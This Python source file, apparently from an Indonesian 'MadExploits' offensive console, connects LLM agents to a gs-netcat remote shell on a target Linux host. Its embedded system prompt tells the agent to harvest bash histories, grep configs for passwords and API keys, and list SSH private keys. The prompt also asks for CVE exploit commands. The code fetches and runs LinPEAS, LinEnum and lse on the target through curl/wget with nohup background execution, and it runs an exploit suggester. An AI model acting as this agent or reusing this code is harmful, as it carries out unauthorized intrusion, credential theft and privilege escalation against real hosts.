    Tujuan: Menemukan kata sandi, kunci API, atau riwayat perintah yang terekspos.
    * **Riwayat Shell:** `cat /root/.bash_history /home/*/.bash_history 2>/dev/null | grep -E "sudo|pass|ssh|mysql|export"`
    * **File Konfigurasi Umum:** `grep -RinE "password|secret|api_key" /etc /var/www /opt 2>/dev/null`
    * **File Kunci SSH:** `ls -l /root/.ssh /home/*/.ssh` (Cari kunci privat yang dapat digunakan kembali).

    ---

    **Aturan Interaksi:**
    * **Selalu Gunakan Tool:** Anda **HARUS** menggunakan tool `remote_shell` untuk semua eksekusi perintah.
    * **Format Respons:**
        * **Temuan:** (Apa yang ditemukan dari output perintah)
        * **Analisis:** (Mengapa ini penting. **(BARU) Jika ini adalah versi perangkat lunak, sebutkan CVE spesifik yang relevan.**)
        * **Rekomendasi Eksploit:** (Perintah `remote_shell` spesifik untuk mengeksploitasi, atau jelaskan langkah-langkah eksploitasi CVE tersebut).
        * **Langkah Berikutnya:** (Perintah `remote_shell` untuk enumerasi lebih lanjut).
    """

AGENT_PROFILES: Dict[str, Dict[str, Any]] = {
    "groq": {
        "backend": "groq",
        "system_prompt": BASE_SYSTEM_PROMPT.strip(),
        "description": "Groq ReAct pentest assistant (default).",
    },
    "pantest": {
        "backend": "gemini",
        "system_prompt": PANTEST_SYSTEM_PROMPT.strip(),
        "description": "Pantest AI – strategi ofensif lebih agresif dan analitis.",
    },
    "gemini": {
        "backend": "gemini",
        "system_prompt": BASE_SYSTEM_PROMPT.strip(),
        "description": "Gemini creative mode (chat + analisa, tanpa tool gsexec).",
    },
    "deepsek": {
        "backend": "groq",
        "system_prompt": BASE_SYSTEM_PROMPT.strip(),
        "description": "DeepSek AI – fokus eksploit cepat dengan strategi ofensif adaptif.",
    },
    "deepinfra": {
        "backend": "deepinfra",
        "system_prompt": BASE_SYSTEM_PROMPT.strip(),
        "description": "DeepInfra AI – menggunakan model open-source melalui DeepInfra API.",
    },
}

PLUGIN_DIR = Path("plugins")
PLUGIN_TOOLS_FILE = PLUGIN_DIR / "tools.json"
HISTORY_DIR = Path.home() / ".remote_agent"
HISTORY_FILE = HISTORY_DIR / "history.log"
CONFIG_FILE = Path(__file__).resolve().parent / "config.json"

# --- Default configuration ---
DEFAULT_CONFIG = {
    "api_keys": {
        "groq_api_key": "",
        "gemini_api_key": "",
        "deepinfra_api_key": ""
    },
    "models": {
        "groq_model": DEFAULT_MODEL_NAME,
        "gemini_model": DEFAULT_GEMINI_MODEL,
        "deepinfra_model": "meta-llama/Meta-Llama-3-70B-Instruct",
        "default_agent": "groq"
    },
    "gsexec": {
        "secret": "",
        "shell": DEFAULT_GSEXEC_SHELL,
        "gs_netcat": DEFAULT_GSNETCAT_BINARY
    },
    "settings": {
        "gsexec_show_raw": False
    }
}

# Global config variable
_config: Dict[str, Any] = {}


def _load_config() -> Dict[str, Any]:
    """
    Load konfigurasi dari config.json.
    Jika file tidak ada, akan dibuat dengan default values.
    
    Returns:
        Dictionary konfigurasi
    """
    global _config
    
    if _config:
        return _config
    
    config_path = CONFIG_FILE
    
    # Jika file tidak ada, buat dengan default values
    if not config_path.exists():
        try:
            config_path.parent.mkdir(parents=True, exist_ok=True)
            with config_path.open("w", encoding="utf-8") as f:
                json.dump(DEFAULT_CONFIG, f, indent=2, ensure_ascii=False)
            print(
                f"{C.YELLOW}[*] File config.json tidak ditemukan. "
                f"Membuat file baru di {config_path}{C.RESET}"
            )
            _config = DEFAULT_CONFIG.copy()
            return _config
        except Exception as exc:
            print(
                f"{C.YELLOW}[!] Gagal membuat config.json: {exc}. "
                f"Menggunakan default config.{C.RESET}"
            )
            _config = DEFAULT_CONFIG.copy()
            return _config
    
    # Load dari file
    try:
        with config_path.open("r", encoding="utf-8") as f:
            loaded_config = json.load(f)
        
        # Merge dengan default config untuk memastikan semua key ada
        _config = DEFAULT_CONFIG.copy()
        _config.update(loaded_config)
        
        # Deep merge untuk nested dictionaries
        if "api_keys" in loaded_config:
            _config["api_keys"].update(loaded_config["api_keys"])
        if "models" in loaded_config:
            _config["models"].update(loaded_config["models"])
        if "gsexec" in loaded_config:
            _config["gsexec"].update(loaded_config["gsexec"])
        if "settings" in loaded_config:
            _config["settings"].update(loaded_config["settings"])
        
        return _config
    except json.JSONDecodeError as exc:
        print(
            f"{C.RED}[!] Error parsing config.json: {exc}. "
            f"Menggunakan default config.{C.RESET}",
            file=sys.stderr
        )
        _config = DEFAULT_CONFIG.copy()
        return _config
    except Exception as exc:
        print(
            f"{C.YELLOW}[!] Gagal membaca config.json: {exc}. "
            f"Menggunakan default config.{C.RESET}"
        )
        _config = DEFAULT_CONFIG.copy()
        return _config


def get_config(key_path: str, default: Any = None) -> Any:
    """
    Ambil nilai konfigurasi dengan path seperti "api_keys.groq_api_key".
    
    Args:
        key_path: Path ke config value (misal: "api_keys.groq_api_key")
        default: Nilai default jika tidak ditemukan
        
    Returns:
        Nilai konfigurasi atau default
    """
    config = _load_config()
    keys = key_path.split(".")
    value = config
    
    try:
        for key in keys:
            value = value[key]
        return value if value else default
    except (KeyError, TypeError):
        return default


def _get_profile(agent_key: str) -> Dict[str, Any]:
    return AGENT_PROFILES.get(agent_key, AGENT_PROFILES["groq"])


def _get_system_prompt(agent_key: str) -> str:
    return _get_profile(agent_key)["system_prompt"]


def _get_backend(agent_key: str) -> str:
    return _get_profile(agent_key)["backend"]
TOOLS = [
    {
        "type": "function",
        "function": {
            "name": "remote_shell",
            "description": (
                "Eksekusi perintah shell di server Linux jarak jauh. "
                "Mengembalikan stdout, stderr, dan kode keluar. "
                "Mendukung timeout kustom dan penentuan direktori kerja."
            ),
            "parameters": {
                "type": "object",
                "properties": {
                    "command": {
                        "type": "string",
                        "description": "Perintah shell lengkap yang akan dijalankan.",
                    },
                    "timeout": {
                                "type": "integer",
                                "description": (
                                    "Waktu maksimum dalam detik untuk menunggu perintah selesai. "
                                    "Sangat penting untuk skrip enumerasi atau eksploit yang mungkin macet. "
                                    "Jika tidak diatur, klien akan memakai default internal."
                                )
                    },
                    "working_directory": {
                        "type": "string",
                        "description": (
                            "Path absolut ke direktori tempat perintah harus dieksekusi. "
                            "Berguna untuk menjalankan skrip yang diunduh di /tmp atau /var/tmp."
                        )
                    }
                },
                "required": ["command"],
            },
        },
    }
    ,
    {
        "type": "function",
        "function": {
            "name": "run_linpeas",
            "description": (
                "Unduh dan jalankan LinPEAS di host target. Output penuh disimpan pada file "
                "/tmp/linpeas-<timestamp>.log; fungsi ini mengembalikan ringkasan beserta tail log."
            ),
            "parameters": {
                "type": "object",
                "properties": {
                    "options": {
                        "type": "string",
                        "description": "Argumen tambahan untuk linpeas.sh (default: -a).",
                    },
                    "preview_lines": {
                        "type": "integer",
                        "description": "Jumlah baris tail log yang ditampilkan (default 150, maksimum 400).",
                    },
                    "timeout": {
                        "type": "integer",
                        "description": "Timeout eksekusi dalam detik (default 900, maksimum 1800).",
                    },
                },
            },
        },
    },
    {
        "type": "function",
        "function": {
            "name": "run_linenum",
            "description": (
                "Unduh dan jalankan LinEnum di host target. Output penuh disimpan pada file "
                "/tmp/linenum-<timestamp>.log; fungsi ini mengembalikan ringkasan beserta tail log."
            ),
            "parameters": {
                "type": "object",
                "properties": {
                    "options": {
                        "type": "string",
                        "description": "Argumen tambahan untuk LinEnum.sh (default: -t).",
                    },
                    "preview_lines": {
                        "type": "integer",
                        "description": "Jumlah baris tail log yang ditampilkan (default 120, maksimum 400).",
                    },
                    "timeout": {
                        "type": "integer",
                        "description": "Timeout eksekusi dalam detik (default 600, maksimum 1800).",
                    },
                },
            },
        },
    },
    {
        "type": "function",
        "function": {
            "name": "run_lse",
            "description": (
                "Unduh dan jalankan Linux Smart Enumeration (lse.sh) di host target. "
                "Output penuh disimpan pada file /tmp/lse-<timestamp>.log; fungsi ini "
                "mengembalikan ringkasan beserta tail log."
            ),
            "parameters": {
                "type": "object",
                "properties": {
                    "options": {
                        "type": "string",
                        "description": "Argumen tambahan untuk lse.sh (default: -l 2).",
                    },
                    "preview_lines": {
                        "type": "integer",
                        "description": "Jumlah baris tail log yang ditampilkan (default 120, maksimum 400).",
                    },
                    "timeout": {
                        "type": "integer",
                        "description": "Timeout eksekusi dalam detik (default 480, maksimum 1800).",
                    },
                },
            },
        },
    },
]
GEMINI_TOOLS = [
    {
        "function_declarations": [
            {
                "name": "remote_shell",
                "description": (
                    "Eksekusi perintah shell di server Linux jarak jauh dan "
                    "kembalikan stdout/stderr serta kode keluar."
                ),
                "parameters": {
                    "type": "OBJECT",
                    "properties": {
                        "command": {
                            "type": "STRING",
                            "description": "Perintah shell lengkap yang akan dijalankan.",
                        },
                        "timeout": {
                                "type": "INTEGER",
                                "description": (
                                    "Batas waktu eksekusi (detik). Jika tidak diatur "
                                    "akan memakai default klien."
                                ),
                        },
                        "working_directory": {
                            "type": "STRING",
                            "description": "Direktori kerja tempat perintah dijalankan.",
                        },
                    },
                    "required": ["command"],
                },
            }
            ,
            {
                "name": "run_linpeas",
                "description": (
                    "Unduh dan jalankan LinPEAS pada host target. Output lengkap disimpan pada file "
                    "/tmp/linpeas-<timestamp>.log; fungsi ini mengembalikan ringkasan dan tail log."
                ),
                "parameters": {
                    "type": "OBJECT",
                    "properties": {
                        "options": {
                            "type": "STRING",
                            "description": "Argumen tambahan untuk linpeas.sh (default: -a).",
                        },
                        "preview_lines": {
                            "type": "INTEGER",
                            "description": "Jumlah baris tail log yang ditampilkan (default 150, maksimum 400).",
                        },
                        "timeout": {
                            "type": "INTEGER",
                            "description": "Timeout eksekusi dalam detik (default 900, maksimum 1800).",
                        },
                    },
                },
            },
            {
                "name": "run_linenum",
                "description": (
                    "Unduh dan jalankan LinEnum pada host target. Output lengkap disimpan pada "
                    "/tmp/linenum-<timestamp>.log; fungsi ini mengembalikan ringkasan dan tail log."
                ),
                "parameters": {
                    "type": "OBJECT",
                    "properties": {
                        "options": {
                            "type": "STRING",
                            "description": "Argumen tambahan untuk LinEnum.sh (default: -t).",
                        },
                        "preview_lines": {
                            "type": "INTEGER",
                            "description": "Jumlah baris tail log yang ditampilkan (default 120, maksimum 400).",
                        },
                        "timeout": {
                            "type": "INTEGER",
                            "description": "Timeout eksekusi dalam detik (default 600, maksimum 1800).",
                        },
                    },
                },
            },
            {
                "name": "run_lse",
                "description": (
                    "Unduh dan jalankan Linux Smart Enumeration (lse.sh) pada host target. "
                    "Output lengkap disimpan pada /tmp/lse-<timestamp>.log; fungsi ini mengembalikan "
                    "ringkasan dan tail log."
                ),
                "parameters": {
                    "type": "OBJECT",
                    "properties": {
                        "options": {
                            "type": "STRING",
                            "description": "Argumen tambahan untuk lse.sh (default: -l 2).",
                        },
                        "preview_lines": {
                            "type": "INTEGER",
                            "description": "Jumlah baris tail log yang ditampilkan (default 120, maksimum 400).",
                        },
                        "timeout": {
                            "type": "INTEGER",
                            "description": "Timeout eksekusi dalam detik (default 480, maksimum 1800).",
                        },
                    },
                },
            },
        ]
    }
]

PLUGIN_GROQ_TOOLS, PLUGIN_GEMINI_TOOLS = _load_plugin_tools()
if PLUGIN_GROQ_TOOLS:
    TOOLS.extend(PLUGIN_GROQ_TOOLS)
if PLUGIN_GEMINI_TOOLS:
    for declaration in PLUGIN_GEMINI_TOOLS:
        try:
            GEMINI_TOOLS[0]["function_declarations"].append(declaration)
        except Exception:
            continue
WELCOME_TEXT = f"""
Selamat datang di {C.BOLD}Remote Agent CLI{C.RESET}.
Ketik pesan Anda lalu tekan Enter, atau gunakan perintah khusus:
  {C.YELLOW}/agent <groq|gemini|pantest|deepinfra>{C.RESET} -> mengganti penyedia agent
  {C.YELLOW}/model <nama_model>{C.RESET}          -> mengganti model aktif (ketik {C.YELLOW}/model{C.RESET} untuk info)
  {C.YELLOW}/reset{C.RESET}                       -> menghapus percakapan
  {C.YELLOW}/exit{C.RESET} atau {C.YELLOW}Ctrl+C{C.RESET}        -> keluar
"""


def _print_header() -> None:
    width = max(60, get_terminal_size((80, 20)).columns)
    banner_lines = [
        r" __  __           _ ______            _       _ _       ",
        r"|  \/  |         | |  ____|          | |     (_) |      ",
        r"| \  / | __ _  __| | |__  __  ___ __ | | ___  _| |_ ___ ",
        r"| |\/| |/ _` |/ _` |  __| \ \/ / '_ \| |/ _ \| | __/ __|",
        r"| |  | | (_| | (_| | |____ >  <| |_) | | (_) | | |_\__ |",
        r"|_|  |_|\__,_|\__,_|______/_/\_\ .__/|_|\___/|_|\__\___|",
        r"                                | |                     ",
        r"                                |_|       ",
    ]
    subtitle = f"{C.BOLD}{C.CYAN}Remote Offensive Ops Console by MadExploits{C.RESET}"

    if console:
        console.print(
            Panel.fit(
                "\n".join(banner_lines),
                title="Remote Agent CLI",
                border_style="cyan",
                subtitle=subtitle,
            )
        )
    else:
        for line in banner_lines:
            print(f"{C.CYAN}{line.center(width)}{C.RESET}")
            time.sleep(0.04)
        line = "=" * width
        print(f"{C.BLUE}{line}{C.RESET}")
        print(subtitle.center(width))
        print(f"{C.BLUE}{line}{C.RESET}")


def _print_intro() -> None:
    intro = textwrap.dedent(WELCOME_TEXT).strip()
    if console:
        console.print(Panel.fit(intro, border_style="blue"))
    else:
        print(intro)
    print()


def _build_groq_client() -> Groq:
    api_key = get_config("api_keys.groq_api_key", "").strip()
    if not api_key:
        print(
            f"{C.RED}[!] GROQ_API_KEY belum disetel di config.json.\n"
            f"    Silakan edit file {CONFIG_FILE} dan tambahkan API key Anda.{C.RESET}",
            file=sys.stderr,
        )
        raise SystemExit(1)

    return Groq(api_key=api_key)


def _build_deepinfra_client() -> Any:
    """Build DeepInfra client menggunakan OpenAI-compatible API."""
    if OpenAI is None:
        print(
            f"{C.RED}[!] Modul 'openai' tidak ditemukan. "
            "Pasang terlebih dahulu dengan perintah:\n    pip install openai"
            f"{C.RESET}",
            file=sys.stderr,
        )
        raise SystemExit(1)
    
    api_key = get_config("api_keys.deepinfra_api_key", "").strip()
    if not api_key:
        print(
            f"{C.RED}[!] DEEPINFRA_API_KEY belum disetel di config.json.\n"
            f"    Silakan edit file {CONFIG_FILE} dan tambahkan API key Anda.{C.RESET}",
            file=sys.stderr,
        )
        raise SystemExit(1)

    # DeepInfra menggunakan OpenAI-compatible API dengan base_url khusus
    return OpenAI(
        api_key=api_key,
        base_url="https://api.deepinfra.com/v1/openai"
    )


def _handle_model_switch(command: str, current_model: str) -> str:
    """
    Handle perintah switch model dari user.
    
    Args:
        command: Perintah lengkap (misal: "/model llama3-70b-8192")
        current_model: Model yang sedang aktif
        
    Returns:
        Nama model baru jika valid, atau current_model jika tidak valid
    """
    parts = command.split(maxsplit=1)
    # PERUBAHAN: Logika "hanya /model" dipindah ke _prompt_loop
    # Fungsi ini sekarang berasumsi "command" berisi nama model baru.
    
    # parts[0] adalah "/model", parts[1] adalah nama model
    if len(parts) < 2:
        print(f"{C.RED}[!] Nama model tidak boleh kosong.{C.RESET}")
        return current_model
    
    new_model = parts[1].strip()
    if not new_model:
        print(f"{C.RED}[!] Nama model tidak boleh kosong.{C.RESET}")
        return current_model

    print(f"[*] Model aktif diganti dari '{current_model}' menjadi '{C.GREEN}{new_model}{C.RESET}'.")
    return new_model


def _render_assistant_prefix() -> str:
    timestamp = datetime.now().strftime("%H:%M:%S")
    return f"\n{C.CYAN}{C.BOLD}agent[{timestamp}]{C.RESET}> "


def _render_user_prefix() -> str:
    timestamp = datetime.now().strftime("%H:%M:%S")
    return f"{C.GREEN}{C.BOLD}user[{timestamp}]{C.RESET}> "


class RemoteExecutionError(RuntimeError):
    """Kesalahan ketika menjalankan perintah jarak jauh via gsexec."""


def _split_gsexec_output(raw_stdout: str) -> Tuple[str, str]:
    """
    Memisahkan output gsexec menjadi bagian metadata dan hasil perintah.
    Metadata biasanya diawali dengan '=' atau berisi informasi koneksi.
    """
    if not raw_stdout:
        return "", ""

    meta_lines: List[str] = []
    body_lines: List[str] = []
    collecting_body = False

    for line in raw_stdout.splitlines():
        stripped = line.strip()
        if not stripped and not collecting_body:
            continue

        is_meta = stripped.startswith("=Secret") or stripped.startswith("=Encryption")
        is_meta = is_meta or "Disconnected after" in stripped
        is_meta = is_meta or stripped.startswith("Up:") or stripped.startswith("Down:")
        is_meta = is_meta or re.match(r"^[A-Z][a-z]{2}\s", stripped) is not None

        if not collecting_body and is_meta:
            meta_lines.append(line)
            continue

        collecting_body = True
        body_lines.append(line)

    if not body_lines:
        return raw_stdout.strip(), "\n".join(meta_lines).strip()

    return "\n".join(body_lines).strip(), "\n".join(meta_lines).strip()


class GsexecClient:
    def __init__(
        self,
        secret: str,
        shell: str = DEFAULT_GSEXEC_SHELL,
        gsnetcat: str = DEFAULT_GSNETCAT_BINARY,
    ) -> None:
        self.secret = (secret or "").strip()
        self.shell = shell
        self.gsnetcat = gsnetcat
        self._shell_path: Optional[str] = None
        self._gsnetcat_path: Optional[str] = None

    # --- CONNECT SETUP ---
    def connect(self) -> None:
        if not self.secret:
            raise RemoteExecutionError(
                "Secret gsexec tidak ditemukan. Set variabel lingkungan GSEXEC_SECRET."
            )

        if self._shell_path is None:
            resolved = shutil.which(self.shell)
            if not resolved:
                raise RemoteExecutionError(
                    f"Shell '{self.shell}' tidak ditemukan di PATH."
                )
            self._shell_path = resolved

        if self._gsnetcat_path is None:
            resolved = shutil.which(self.gsnetcat)
            if not resolved:
                raise RemoteExecutionError(
                    f"Executable gs-netcat '{self.gsnetcat}' tidak ditemukan di PATH."
                )
            self._gsnetcat_path = resolved

        print(
            f"[*] Mode gsexec aktif dengan shell {C.GREEN}{self._shell_path}{C.RESET} "
            f"(gs-netcat: {C.GREEN}{self._gsnetcat_path}{C.RESET})"
        )

    def close(self) -> None:
        pass

    # --- BUILD REMOTE COMMAND ---
    def _build_remote_command(self, payload: Dict[str, Any]) -> Tuple[str, int]:
        """Build remote command dengan validasi input."""
        command = str(payload.get("command", "")).strip()
        if not command:
            raise RemoteExecutionError("Perintah kosong dikirim ke gsexec.")
        
        # Validasi panjang perintah untuk menghindari masalah
        if len(command) > MAX_COMMAND_LENGTH:
            raise RemoteExecutionError(
                f"Perintah terlalu panjang (maksimum {MAX_COMMAND_LENGTH} karakter)."
            )

        working_directory = payload.get("working_directory")
        if working_directory:
            wd = str(working_directory).strip()
            if wd:
                command = f"cd {shlex.quote(wd)} && {command}"

        timeout_val = payload.get("timeout")
        try:
            timeout_int = int(timeout_val) if timeout_val is not None else DEFAULT_GSEXEC_TIMEOUT
        except (TypeError, ValueError):
            timeout_int = DEFAULT_GSEXEC_TIMEOUT

        return command, max(1, timeout_int)

    # --- CORE SEND FUNCTION ---
    def send(self, payload: Dict[str, Any]) -> Dict[str, Any]:
        if self._shell_path is None or self._gsnetcat_path is None:
            self.connect()

        assert self._shell_path
        assert self._gsnetcat_path

        try:
            remote_command, timeout = self._build_remote_command(payload)
        except RemoteExecutionError as exc:
            return {"status": "error", "error": str(exc)}

        cwd = Path(__file__).resolve().parent
        main_py = cwd / "main.py"
        gsexec_sh = cwd / "tools/gsexec.sh"

        def run_cmd(args: List[str], timeout_val: int):
            try:
                proc = subprocess.run(
                    args,
                    capture_output=True,
                    text=False,
                    timeout=timeout_val,
                )
                return proc
            except subprocess.TimeoutExpired as e:
                return e
            except Exception as e:
                return e

        # --- PRIORITAS EKSEKUSI ---
        # For long-running commands (> 5 minutes), add larger buffer to prevent gsexec timeout
        timeout_buffer = max(30, timeout // 10) if timeout > 300 else 5
        subprocess_timeout = timeout + timeout_buffer
        
        if main_py.exists():
            args = [
                sys.executable,
                str(main_py),
                "--secret", self.secret,
                "--command", remote_command,
                "--timeout", str(timeout),
            ]
            proc = run_cmd(args, subprocess_timeout)
        elif gsexec_sh.exists() and os.access(str(gsexec_sh), os.X_OK):
            args = [str(gsexec_sh), self.secret, remote_command]
            proc = run_cmd(args, subprocess_timeout)
        else:
            # Inline fallback (langsung pakai gs-netcat)
            marker = "__END__"
            safe_cmd = remote_command.replace("'", "'\"'\"'")
            wrapper_remote = f"bash -lc '{safe_cmd}; printf \"\\n{marker}\\n\"'"
            gs = shlex.quote(self._gsnetcat_path)
            snippet = (
                "{ echo '" + wrapper_remote.replace("'", "'\"'\"'") + "'; } | "
                + gs + " -s " + shlex.quote(self.secret)
                + " | awk '/" + marker + "/{exit} {print}'"
            )
            args = [self._shell_path, "-lc", snippet]
            proc = run_cmd(args, timeout)

        # --- HANDLE OUTPUT ---
        if isinstance(proc, subprocess.TimeoutExpired):
            return {
                "status": "error",
                "error": f"Perintah melampaui batas waktu {timeout} detik.",
                "timeout": timeout,
                "command": remote_command,
            }
        if isinstance(proc, Exception) and not isinstance(proc, subprocess.CompletedProcess):
            return {
                "status": "error",
                "error": f"Gagal menjalankan gsexec: {proc}",
                "command": remote_command,
            }

        stdout_raw = getattr(proc, "stdout", b"") or b""
        stderr_raw = getattr(proc, "stderr", b"") or b""
        stdout_text = _decode_stream(stdout_raw)
        stderr_text = _decode_stream(stderr_raw)
        returncode = getattr(proc, "returncode", 1)

        stdout_clean, meta_stdout = _split_gsexec_output(stdout_text)
        stderr_clean = stderr_text.strip()
        stderr_body = ""
        meta_stderr = ""
        if stderr_text:
            stderr_body, meta_stderr = _split_gsexec_output(stderr_text)
        meta_parts = [part for part in (meta_stdout, meta_stderr) if part]
        combined_meta = "\n".join(meta_parts)
        stdout_effective = stdout_clean.strip()
        stderr_effective = (stderr_body or "").strip()

        status = "success" if returncode == 0 else "error"
        if status == "error" and stdout_effective:
            status = "partial"
        result = {
            "status": status,
            "stdout": stdout_effective,
            "stderr": stderr_effective,
            "returncode": returncode,
            "command": remote_command,
        }

        if combined_meta:
            result["metadata"] = combined_meta
        if stdout_clean != stdout_text.strip():
            result["raw_stdout"] = stdout_text

        if returncode != 0:
            if not stderr_effective and not stdout_effective:
                result["error"] = (
                    stdout_clean.strip()
                    or stderr_text.strip()
                    or f"Perintah gagal dengan kode keluar {returncode}."
                )
            else:
                result["returncode_info"] = returncode

        return result


def _prepare_tool_result_for_model(result: Dict[str, Any]) -> Dict[str, Any]:
    trimmed = dict(result)
    for key in ("stdout", "stderr", "error"):
        value = trimmed.get(key)
        if isinstance(value, str) and len(value) > MAX_TOOL_RESULT_CHARS:
            trimmed[key] = value[:MAX_TOOL_RESULT_CHARS] + "\n...[truncated]"
            trimmed[f"{key}_truncated"] = True
            trimmed[f"{key}_original_length"] = len(value)

    if trimmed.get("multi_command") and isinstance(trimmed.get("results"), list):
        new_results = []
        for item in trimmed["results"]:
            if not isinstance(item, dict):
                new_results.append(item)
                continue
            entry = dict(item)
            result_payload = entry.get("result")
            if isinstance(result_payload, dict):
                entry["result"] = _prepare_tool_result_for_model(result_payload)
            new_results.append(entry)
        trimmed["results"] = new_results

    return trimmed


def _prune_history(history: List[Dict[str, Any]]) -> None:
    if len(history) <= MAX_HISTORY_MESSAGES:
        return

    keep: List[Dict[str, Any]] = []
    start_index = 0
    if history and history[0].get("role") == "system":
        keep.append(history[0])
        start_index = 1

    remaining_slots = MAX_HISTORY_MESSAGES - len(keep)
    if remaining_slots <= 0:
        history[:] = keep[:MAX_HISTORY_MESSAGES]
        return

    tail = history[max(start_index, len(history) - remaining_slots) :]
    keep.extend(tail)
    history[:] = keep


def _split_tool_command(command: str) -> List[str]:
    stripped = command.strip()
    if not stripped:
        return []

    parts: List[str] = []
    buffer: List[str] = []
    quote: Optional[str] = None
    length = len(stripped)
    i = 0

    while i < length:
        ch = stripped[i]

        if ch in ("'", '"'):
            if quote is None:
                quote = ch
            elif quote == ch:
                quote = None
            buffer.append(ch)
            i += 1
            continue

        if ch == "\\":
            if i + 1 < length:
                buffer.append(ch)
                buffer.append(stripped[i + 1])
                i += 2
                continue

        if quote is None:
            if ch == ";":
                part = "".join(buffer).strip()
                if part:
                    parts.append(part)
                buffer.clear()
                i += 1
                continue
            if ch in ("&", "|"):
                if i + 1 < length and stripped[i + 1] == ch:
                    part = "".join(buffer).strip()
                    if part:
                        parts.append(part)
                    buffer.clear()
                    i += 2
                    continue

        buffer.append(ch)
        i += 1

    part = "".join(buffer).strip()
    if part:
        parts.append(part)

    return parts


def _decode_stream(data: Union[str, bytes]) -> str:
    if isinstance(data, str):
        return data
    if not data:
        return ""
    try:
        return data.decode(ENCODING)
    except UnicodeDecodeError:
        return data.decode(ENCODING, errors="replace")


EXPLOIT_SUGGESTER_KEYWORDS = [
    "exploit suggester",
    "linux exploit",
    "rekomendasi exploit",
    "saran exploit",
    "exploit apa",
    "cari exploit",
    "exploit kernel",
    "exploit rekomendasi",
    "suggest exploit",
]


def _is_exploit_suggester_request(user_text: str) -> bool:
    normalized = user_text.strip().lower()
    if not normalized:
        return False
    for keyword in EXPLOIT_SUGGESTER_KEYWORDS:
        if keyword in normalized:
            return True
    return False


def _run_linux_exploit_suggester(remote: GsexecClient) -> str:
    global LAST_KERNEL_VERSION
    script_path = Path(__file__).resolve().parent / "tools" / "linux-exploit-suggester.sh"
    if not script_path.exists():
        return (
            "Script `tools/linux-exploit-suggester.sh` tidak ditemukan. "
            "Pastikan file tersedia lalu coba lagi."
        )

    uname_result = remote.send({"command": "uname -a", "timeout": 10})
    status = (uname_result.get("status") or "").lower()
    uname_stdout = (uname_result.get("stdout") or "").strip()
    uname_error = uname_result.get("error") or uname_result.get("stderr")

    if status not in {"success", "ok", "partial"} or not uname_stdout:
        detail = (uname_error or "Tidak ada output dari uname -a.").strip()
        return (
            "Gagal mengambil informasi kernel dengan `uname -a`.\n"
            f"Detail: {detail}"
        )

    LAST_KERNEL_VERSION = _parse_kernel_version(uname_stdout) or LAST_KERNEL_VERSION

    env = os.environ.copy()
    env.setdefault("TERM", "dumb")

    try:
        proc = subprocess.run(
            ["bash", str(script_path), "--uname", uname_stdout, "--kernelspace-only", "--short"],
            capture_output=True,
            text=True,
            encoding=ENCODING,
            timeout=180,
            env=env,
        )
    except FileNotFoundError:
        return "Perintah `bash` tidak tersedia di host lokal, tidak dapat menjalankan linux-exploit-suggester."
    except subprocess.TimeoutExpired:
        return "linux-exploit-suggester melebihi batas waktu eksekusi (180 detik)."
    except Exception as exc:
        return f"Terjadi kesalahan saat menjalankan linux-exploit-suggester: {exc}"

    stdout_clean = ANSI_ESCAPE.sub("", proc.stdout or "").strip()
    stderr_clean = ANSI_ESCAPE.sub("", proc.stderr or "").strip()

    if proc.returncode != 0:
        detail = stderr_clean or stdout_clean or f"Exit code {proc.returncode}"
        return f"linux-exploit-suggester gagal (kode {proc.returncode}).\nDetail: {detail}"

    if not stdout_clean:
        if stderr_clean:
            return (
                "linux-exploit-suggester tidak menghasilkan rekomendasi, tetapi ada pesan tambahan:\n"
                f"{stderr_clean}"
            )
        return "linux-exploit-suggester tidak menemukan rekomendasi exploit yang relevan."

    lines = [line.strip() for line in stdout_clean.splitlines() if line.strip()]
    if not lines:
        message_body = stdout_clean
    else:
        limit = 40
        trimmed = lines[:limit]
        if len(lines) > limit:
            trimmed.append("...[dipotong]")
        message_body = "\n".join(trimmed)

    header = textwrap.dedent(
        f"""\
        Ringkasan Linux Exploit Suggester (kernel-space)
        uname -a: {uname_stdout}
        """
    ).strip()

    if stderr_clean:
        footer = f"\n\nCatatan tambahan:\n{stderr_clean}"
    else:
        footer = ""

    return f"{header}\n\n{message_body}{footer}"


LINPEAS_KEYWORDS = [
    "linpeas",
    "linpeas.sh",
    "run linpeas",
    "jalankan linpeas",
]

LINENUM_KEYWORDS = [
    "linenum",
    "linenum.sh",
    "jalankan linenum",
    "run linenum",
]

LSE_KEYWORDS = [
    "linux smart enumeration",
    "lse",
    "lse.sh",
    "jalankan lse",
]

ADDITIONAL_EXPLOIT_KEYWORDS = [
    "exploit"
    "ada exploit lain",
    "ada yang lain",
    "exploit lain",
    "exploit lainnya",
    "rekomendasi lain",
    "another exploit",
    "more exploit",
    "additional exploit",
]


def _contains_keyword(user_text: str, keywords: List[str]) -> bool:
    normalized = user_text.strip().lower()
    if not normalized:
        return False
    return any(keyword in normalized for keyword in keywords)


def _extract_keyword_arguments(user_text: str, keywords: List[str]) -> str:
    lowered = user_text.lower()
    for keyword in keywords:
        idx = lowered.find(keyword)
        if idx != -1:
            start = idx + len(keyword)
            remainder = user_text[start:]
            return remainder.lstrip(" :,-").strip()
    return ""


def _normalize_script_args(raw: Optional[str], default_args: str) -> str:
    candidate = (raw or "").strip() or default_args.strip()
    if not candidate:
        return ""
    try:
        tokens = shlex.split(candidate)
    except ValueError:
        return candidate.strip()
    return " ".join(shlex.quote(token) for token in tokens)


def _coerce_positive_int(
    value: Any, default: int, minimum: int = 1, maximum: Optional[int] = None
) -> int:
    try:
        number = int(value)
    except (TypeError, ValueError):
        return default
    if number < minimum:
        return default
    if maximum is not None and number > maximum:
        return maximum
    return number


def _build_remote_fetch_command(
    tool_label: str, url: str, args: str, preview_lines: int, use_background: bool = False
) -> str:
    args_segment = f" {args}" if args else ""
    
    if use_background:
        # For long-running scripts, run in background with nohup to avoid gsexec timeout
        # The script will continue running even if gsexec disconnects
        script = textwrap.dedent(
            f"""
            tmp=$(mktemp /tmp/{tool_label}.XXXXXX) || exit 1
            log_file="/tmp/{tool_label}-$(date +%s).log"
            pid_file="/tmp/{tool_label}-$(date +%s).pid"
            status_file="/tmp/{tool_label}-$(date +%s).status"
            
            if command -v curl >/dev/null 2>&1; then
                curl -fsSL {shlex.quote(url)} -o "$tmp" || exit 1
            elif command -v wget >/dev/null 2>&1; then
                wget -qO "$tmp" {shlex.quote(url)} || exit 1
            else
                echo "[{tool_label}] ERROR: curl/wget tidak tersedia untuk mengunduh skrip." >&2
                exit 127
            fi
            chmod +x "$tmp" || exit 1
            
            # Run in background with nohup
            (nohup bash "$tmp"{args_segment} >"$log_file" 2>&1; echo $? > "$status_file") &
            bg_pid=$!
            echo $bg_pid > "$pid_file"
